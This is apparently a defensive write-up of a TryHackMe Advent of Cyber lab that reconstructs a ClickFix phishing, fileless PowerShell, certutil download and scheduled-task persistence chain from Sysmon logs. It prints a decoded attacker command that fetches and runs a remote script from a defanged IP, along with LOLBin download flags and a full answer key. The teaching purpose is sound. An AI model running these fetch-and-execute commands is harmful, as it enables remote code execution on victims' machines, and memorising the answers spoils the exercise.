# Homemade | AoC 2026 | Day 18 | TryHackMe

<img width="1920" height="727" alt="image" src="https://github.com/user-attachments/assets/21bf2726-f8c8-4a8f-b607-57c3e47bbab4" />

🔗 **Room:** https://tryhackme.com/room/livingofftheland-aoc2026-c6bd7rx4o6

| | |
| :--- | :--- |
| **Platform** | TryHackMe |
| **Event** | Advent of Cyber 2026, Day 18 |
| **Tools Used** | [Windows Event Viewer](https://learn.microsoft.com/en-us/shows/inside/event-viewer), [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) logs, [CyberChef](https://gchq.github.io/CyberChef/) |
| **Skills** | [Living Off the Land (LOTL)](https://lolbas-project.github.io/), LOLBin abuse, Sysmon log analysis, fileless attack chain reconstruction |

---

## 📑 Table of Contents

1. [Task 1 | Introduction](#task-1--introduction)
2. [Task 2 | Living off the land](#task-2--living-off-the-land)
3. [Task 3 | From Phishing to LOTL Execution](#task-3--from-phishing-to-lotl-execution)
4. [Task 4 | Downloading the malicious executables](#task-4--downloading-the-malicious-executables)
5. [Task 5 | Keeping Access](#task-5--keeping-access)
6. [Quick Reference](#-quick-reference)
7. [References](#-references)

---

## Task 1 | Introduction

<img width="960" height="150" alt="image" src="https://github.com/user-attachments/assets/5b460c10-e906-4ee6-8abc-328a9fb95b19" />

You are McSkidy, working alone from your SOC hall on generator power. An EDR alert just fired for unusual outbound network activity from `WAREVILLE-DSKTP-007`, a workstation belonging to **Marge Reeves**, a control-room technician. No antivirus alerts preceded it.

Your job is to walk backward through the logs, stage by stage, and reconstruct exactly what the GET Bandits did to this machine before the blackout.

<img width="600" height="400" alt="image" src="https://github.com/user-attachments/assets/fca90d79-bcdd-424e-80ec-8483f01c1899" />

### 🎯 Learning Objectives

By the end of this room, you will be able to:

- Understand what **Living Off the Land (LOTL)** is and why attackers abuse trusted Windows tools (**LOLBins**) instead of custom malware
- Learn why LOTL attacks evade traditional antivirus and blend into normal admin activity
- Analyze [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) logs to reconstruct a fileless attack chain from execution to download to persistence

### 📋 Prerequisites

- [AoC Day 16 room (Log Analysis)](https://tryhackme.com/room/loganalysis-aoc2026-84rlodr7fx)
- A Sysmon room, or a basic understanding of [Sysmon logs](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)

### 🖥️ Accessing the Lab

Start the lab machine to investigate the incident. It opens a Windows machine in split screen. On the Desktop you will find the **log artifacts** and a **reconstructed phishing website** that was the source of the attack.

<img width="1800" height="1200" alt="image" src="https://github.com/user-attachments/assets/50584107-695f-41ac-9629-cc6b26b77c1b" />

---

## Task 2 | Living off the land

### 🌿 What is Living Off the Land?

McSkidy has pulled a full week of antivirus alerts from Wareville Power Grid's fleet, spanning right up to the moment the lights went out, and finds **zero hits** related to the intrusion. Nothing was flagged because the GET Bandits never dropped custom malware on disk. Every tool they used was already sitting on the machine, signed by Microsoft, and used by IT teams every single day.

This is **Living Off the Land (LOTL)**: using legitimate, pre-installed, trusted operating system processes, often called **LOLBins** (*Living Off the Land Binaries*), to execute malicious code, move inside the network, or exfiltrate data, instead of bringing in custom malware. It is exactly the kind of quiet, patient tradecraft you would expect from advanced attackers like the GET Bandits.

### 🛡️ Why it works so well against defenses

| Reason | Explanation |
| :--- | :--- |
| **Trusted signature** | The process is digitally signed by Microsoft or a trusted vendor, which can lure defenders into thinking the execution is fully legitimate. |
| **Signature-based AV** | Traditional AV looks for known-bad files, not known-good tools being misused. |
| **Blends into admin noise** | The same tools admins use for legitimate work: PowerShell, Command Prompt (CMD), Scheduled Tasks, `certutil`, `rundll32`, etc. |
| **Less forensic residue** | No new executable to reverse-engineer, especially in fileless / memory-only attacks. |

> [!IMPORTANT]
> This does not mean it is undetectable. Detection has to shift from *"is this file bad?"* to *"is this normal tool being used in an abnormal way?"*. That shift in thinking is exactly what McSkidy needs right now, with the generator burning fuel and the clock running.

> 📚 **Reference:** the [LOLBAS project](https://lolbas-project.github.io/) catalogs Windows processes with documented abuse potential. Its Unix/Linux counterpart is [GTFOBins](https://gtfobins.github.io/). You won't memorise them; you'll learn to recognise the **pattern of abuse**, which is what this room focuses on.

### ✅ Questions and Answers

| # | Question | Answer |
| :-: | :--- | :--- |
| 1 | What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques? | `Lolbas` |

---

## Task 3 | From Phishing to LOTL Execution

### 🎣 From Phishing to Living Off the Land Execution

It starts, as most intrusions do, with a **phishing email**, and this one is personal. Marge Reeves received the same town-wide "Winter Paid Leave Program" email as everyone else, but hers came with a link to "confirm" the details: a *Wareville Paid Leave Claim Portal* page asking her to verify she is human before viewing her payout confirmation.

The page shows what looks like an ordinary CAPTCHA: a checkbox reading **"Verify you are human"**. Clicking it does not solve anything. It runs JavaScript that silently copies a PowerShell command to Marge's clipboard, then swaps in "Additional verification required" instructions:

<img width="2925" height="1480" alt="image" src="https://github.com/user-attachments/assets/fd3e6823-6659-43ed-9174-a8733731106a" />

This is **ClickFix**: a fake-CAPTCHA with a "paste-and-run" social engineering technique. There is no exploit or malicious attachment for a mail gateway or AV to flag. Marge does exactly what the page says, and in doing so runs the attacker's command herself, in her own user context, via the Windows Run dialog (`Win + R`).

> [!WARNING]
> Marge uses the **Administrator** account for her daily work, so the payload runs with those privileges.

<img width="818" height="452" alt="image" src="https://github.com/user-attachments/assets/45e3e30b-7867-4c3b-9e63-20ca4ad5d335" />

If you want to test it yourself, a replica of the attacker's website is on the lab machine under the **Wareville Rewards** file on the Desktop.

### 🔬 Investigating the Living Off the Land Execution

Now that you understand how the attacker tricked Marge, start investigating what was executed on her machine. On the Windows host, open the event log file `task3-logs.evtx` on the Desktop. It contains [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) events for:

| Sysmon Event ID | Meaning |
| :-: | :--- |
| **1** | Process creation |
| **3** | Network connection made by the same process |

<img width="1583" height="1276" alt="image" src="https://github.com/user-attachments/assets/6eacdbfd-f98d-41f5-b79a-ed765f78e489" />

Start by opening the **Event ID 1** (process creation) event:

<img width="2550" height="1230" alt="image" src="https://github.com/user-attachments/assets/7c6c93b7-c2bf-4a4a-ba06-30b815603cc4" />

The PowerShell process executed an **encoded command** that we cannot read. It is a [Base64](https://en.wikipedia.org/wiki/Base64) encoded command. Decode it with [CyberChef](https://gchq.github.io/CyberChef/) using the recipe **From Base64**, followed by **Decode Text** with the **UTF-16LE (1200)** encoding. The decoded command is:

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

> [!NOTE]
> The URL above was defanged.

This is a classic [PowerShell](https://attack.mitre.org/techniques/T1059/001/) download. In plain terms, the code reaches out to the internet, grabs a code file, and runs it immediately. It hands that script to `Invoke-Expression` (`IEX` for short), which runs everything straight from the computer's memory.

Now open the **Event ID 3** event to confirm that the PowerShell command executed and made a network connection to the GET Bandits' malicious server:

<img width="2290" height="920" alt="image" src="https://github.com/user-attachments/assets/271322ab-3ae7-4621-81a6-a0cf5c20ee3d" />

Since the code is never saved as a file on the hard drive, a normal antivirus that checks files has nothing to catch. Signals spotted so far:

| Signal | Why it matters |
| :--- | :--- |
| `explorer.exe` spawning `powershell.exe` | A common, legitimate-looking process relationship. But in this case it means a copy-pasted PowerShell command in the `Win + R` window. |
| `-EncodedCommand` / `-enc` / `-ec` | Obfuscates commands from log review and simple string-matching detections. |
| `-w hidden`, `-nop` | The attacker hides the window and keeps it silent, so the user cannot see what runs in the background. |
| `IEX (...).DownloadString(...)` | Fileless download-and-execute. The code never lands on disk. |

### ✅ Questions and Answers

| # | Question | Answer |
| :-: | :--- | :--- |
| 1 | Which process is the parent of `powershell.exe` in the Sysmon log? | `explorer.exe` |
| 2 | After decoding the Base64 command, what URL does the script attempt to download from? | `hxxp://179[.]197[.]236[.]7/update.ps1` |
| 3 | Which PowerShell command did the attacker use to run the downloaded script directly in memory? | `IEX` |

**📸 Screenshots for each question:**

#### Q1. Which process is the parent of `powershell.exe` in the Sysmon log?

<img width="1920" height="771" alt="image" src="https://github.com/user-attachments/assets/cbf0242a-0fdd-400e-8c46-aa50d4808ed1" />

**Answer:** `explorer.exe`

#### Q2. After decoding the Base64 command, what URL does the script attempt to download from?

<img width="1920" height="763" alt="image" src="https://github.com/user-attachments/assets/79efe8e2-6451-4f30-b72a-cc2b583f4392" />

**Answer:** `hxxp://179[.]197[.]236[.]7/update.ps1` (defanged)

#### Q3. Which PowerShell command did the attacker use to run the downloaded script directly in memory?

**Answer:** `IEX`

---

## Task 4 | Downloading the malicious executables

### 📥 Downloading Files with LOLBins

The `update.ps1` code the attackers used has only one job: to fetch the real **second stage** of the attack. To do this, it uses another LOLBin called [`certutil.exe`](https://lolbas-project.github.io/lolbas/Binaries/Certutil/). It is a normal Windows tool meant for working with certificates, but it can also download files using a parameter called `-urlcache`. Attackers love tricks like this because the tool is already on the system and looks harmless, so it rarely raises alarms.

`certutil.exe` is just one way to download files with a LOLBin. Other legitimate Windows tools can do the same:

| LOLBin | What it is | Reference |
| :--- | :--- | :--- |
| `certutil.exe` | Certificate tool that can download files with `-urlcache` | [LOLBAS](https://lolbas-project.github.io/lolbas/Binaries/Certutil/) |
| `bitsadmin.exe` | Manages background file transfers (like Windows updates); can be told to download a file from a web address | [LOLBAS](https://lolbas-project.github.io/lolbas/Binaries/Bitsadmin/) |
| `curl.exe` | A legitimate download tool built into Windows, commonly used to grab files from websites | [LOLBAS](https://lolbas-project.github.io/lolbas/Binaries/Curl/) |
| `mshta.exe` | Designed to run HTML application files, but can fetch and execute content straight from a URL | [LOLBAS](https://lolbas-project.github.io/lolbas/Binaries/Mshta/) |

> 📚 **MITRE ATT&CK:** downloading tools onto a victim is [T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/).

### 🔬 Investigating the Malicious Download

Open the event log file `task4-logs.evtx` on the Desktop. It contains Sysmon events for:

| Sysmon Event ID | Meaning |
| :-: | :--- |
| **1** | Process execution |
| **3** | Network connection made by the same process |
| **11** | File download created on the host |

<img width="1584" height="1272" alt="image" src="https://github.com/user-attachments/assets/afc3e6ca-5632-4a34-a5e2-4f5b7d5322e1" />

Start with the **Event ID 1** (Process Creation) event:

<img width="2550" height="1230" alt="image" src="https://github.com/user-attachments/assets/5e8f18c8-6f5b-4a93-954c-2c5309080f6b" />

Seconds later, the same process successfully made a network connection. Look at the **Event ID 3** (Network Connection) event:

<img width="2060" height="900" alt="image" src="https://github.com/user-attachments/assets/e4c29ae1-4638-4ae3-bd93-e737415a60f4" />

Lastly, a file was created on the system, matching the target file on the attacker's web server, which indicates the download succeeded. Look at the **Event ID 11** (File Created) event:

<img width="2060" height="480" alt="image" src="https://github.com/user-attachments/assets/d8274fb2-d44c-48c3-80ff-1519ccbf90cb" />

> [!IMPORTANT]
> `certutil.exe` is genuinely used by legitimate sysadmins. If you only look at the process name, you will never suspect an attack. You need the **combination of parent process, arguments, and destination address** to make the call and spot the attacker using a legitimate tool to download malicious code.

### ✅ Questions and Answers

| # | Question | Answer |
| :-: | :--- | :--- |
| 1 | What `certutil` flag combination is being abused here to download a file instead of caching a certificate? | `-urlcache -split -f` |
| 2 | Where is the file written to disk as a result of the command? | `C:\Windows\stage2.exe` |

**📸 Screenshots for each question:**

#### Q1. What `certutil` flag combination is being abused here to download a file instead of caching a certificate?

<img width="1920" height="795" alt="image" src="https://github.com/user-attachments/assets/1bddb2cb-e230-4d7f-a132-d7c8793cb72d" />

**Answer:** `-urlcache -split -f`

#### Q2. Where is the file written to disk as a result of the command?

**Answer:** `C:\Windows\stage2.exe`

---

## Task 5 | Keeping Access

### 🔁 Keeping Access Using LOLBins

With `stage2.exe` staged in `C:\Windows\`, the GET Bandits need it to survive a reboot or a cleanup attempt. This is called **persistence**, and to achieve it they register a **scheduled task**, another everyday admin tool disguised to blend in.

A scheduled task is a job Windows runs automatically at a set time or event, like when the computer starts up or a user logs in. Windows and businesses use them constantly for harmless things like nightly backups. The catch is that attackers can create their own task to quietly relaunch their malware, so even after a reboot or a kill, it simply starts back up.

> 📚 **MITRE ATT&CK:** [T1053.005: Scheduled Task/Job: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/). LOLBAS entry: [`schtasks.exe`](https://lolbas-project.github.io/lolbas/Binaries/Schtasks/).

### 🔬 Investigating the Malicious Scheduled Task

Open the event log file `task5-logs.evtx` on the Desktop. It contains Sysmon process execution events, so use a filter to show only logs with **Event ID 1**.

<img width="1582" height="1267" alt="image" src="https://github.com/user-attachments/assets/29b7e5e0-3276-419a-b7ae-276080e4b9a0" />

The attacker created a scheduled task, with a name similar to a legitimate Windows update process, set to run **every time a user logs on**:

<img width="2550" height="1230" alt="image" src="https://github.com/user-attachments/assets/8856b5fb-3052-4f07-bf97-b90223961d6a" />

### 🧩 Wrapping it up

Back at the SOC hall, McSkidy now has what she needed: a full picture of how the GET Bandits got a foothold at Wareville Power Grid, all without tripping a single AV alert, or even using any shady tools. Here is how the attacker used legitimate Windows utilities to compromise the infrastructure:

<img width="600" height="469" alt="image" src="https://github.com/user-attachments/assets/02137e94-c09c-44f9-963b-6167009aeb4f" />

| Stage | What happened | LOLBin / technique |
| :--- | :--- | :--- |
| 1. Initial access | ClickFix fake CAPTCHA tricks Marge into pasting a command in `Win + R` | Social engineering, `explorer.exe` |
| 2. Execution | Encoded PowerShell downloads and runs `update.ps1` in memory | `powershell.exe`, `IEX` |
| 3. Download | Second stage `stage2.exe` fetched to `C:\Windows\` | `certutil.exe -urlcache -split -f` |
| 4. Persistence | Scheduled task relaunches the malware at every logon | `schtasks.exe` |

Answer the questions below to conclude your investigation alongside McSkidy.

### ✅ Questions and Answers

| # | Question | Answer |
| :-: | :--- | :--- |
| 1 | What native Windows utility is used to establish persistence in this stage? | `schtasks.exe` |
| 2 | What user context does the scheduled task run as? | `System` |

**📸 Screenshots for each question:**

#### Q1. What native Windows utility is used to establish persistence in this stage?

<img width="1920" height="755" alt="image" src="https://github.com/user-attachments/assets/31bf9198-7823-4305-96ff-4fd37d603909" />

**Answer:** `schtasks.exe`

#### Q2. What user context does the scheduled task run as?

**Answer:** `System`

### 🧾 All Answers at a Glance

| # | Task | Question | Answer |
| :-: | :--- | :--- | :--- |
| 1 | Task 2 | What project catalogs known Windows LOLBins? | `Lolbas` |
| 2 | Task 3 | Which process is the parent of `powershell.exe`? | `explorer.exe` |
| 3 | Task 3 | What URL does the decoded script download from? | `hxxp://179[.]197[.]236[.]7/update.ps1` |
| 4 | Task 3 | Which command runs the downloaded script in memory? | `IEX` |
| 5 | Task 4 | Which `certutil` flag combination is abused to download a file? | `-urlcache -split -f` |
| 6 | Task 4 | Where is the file written to disk? | `C:\Windows\stage2.exe` |
| 7 | Task 5 | Which native Windows utility establishes persistence? | `schtasks.exe` |
| 8 | Task 5 | What user context does the scheduled task run as? | `System` |

---

## 🔖 Quick Reference

| Goal | Where to look / what to use |
| :--- | :--- |
| Spot process execution | Sysmon **Event ID 1** (Process Creation) |
| Spot outbound connections | Sysmon **Event ID 3** (Network Connection) |
| Spot downloaded files | Sysmon **Event ID 11** (File Created) |
| Decode a PowerShell `-enc` command | CyberChef: *From Base64* then *Decode Text* (UTF-16LE) |
| Suspicious parent/child | `explorer.exe` spawning `powershell.exe` |
| Suspicious PowerShell flags | `-EncodedCommand`, `-enc`, `-ec`, `-w hidden`, `-nop` |
| Fileless download-and-run | `IEX (New-Object Net.WebClient).DownloadString(...)` |
| LOLBin file download | `certutil -urlcache -split -f`, `bitsadmin`, `curl`, `mshta` |
| Persistence check | Scheduled tasks created with `schtasks.exe` |

---

## 📚 References

### 🔧 Tools and Projects

| Resource | Link |
| :--- | :--- |
| LOLBAS (Windows LOLBins) | [lolbas-project.github.io](https://lolbas-project.github.io/) |
| GTFOBins (Unix/Linux counterpart) | [gtfobins.github.io](https://gtfobins.github.io/) |
| Sysmon | [Microsoft Sysinternals](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) |
| CyberChef | [gchq.github.io/CyberChef](https://gchq.github.io/CyberChef/) |

### 🧠 Concepts and Techniques

| Topic | Link |
| :--- | :--- |
| Base64 | [Wikipedia](https://en.wikipedia.org/wiki/Base64) |
| MITRE ATT&CK: PowerShell (T1059.001) | [attack.mitre.org](https://attack.mitre.org/techniques/T1059/001/) |
| MITRE ATT&CK: System Binary Proxy Execution (T1218) | [attack.mitre.org](https://attack.mitre.org/techniques/T1218/) |
| MITRE ATT&CK: Ingress Tool Transfer (T1105) | [attack.mitre.org](https://attack.mitre.org/techniques/T1105/) |
| MITRE ATT&CK: Scheduled Task (T1053.005) | [attack.mitre.org](https://attack.mitre.org/techniques/T1053/005/) |

### 🚀 Keep Digging (TryHackMe)

- [**Metasploit: The Basics**](https://tryhackme.com/room/metasploitthebasics) (red team perspective): the opposite approach to Living Off the Land, where attackers bring their own exploitation toolkit.
- [**Pyramid of Pain**](https://tryhackme.com/room/pyramidofpainax) (blue team perspective): why detecting attacker behaviour is more effective than blocking hashes or tools.
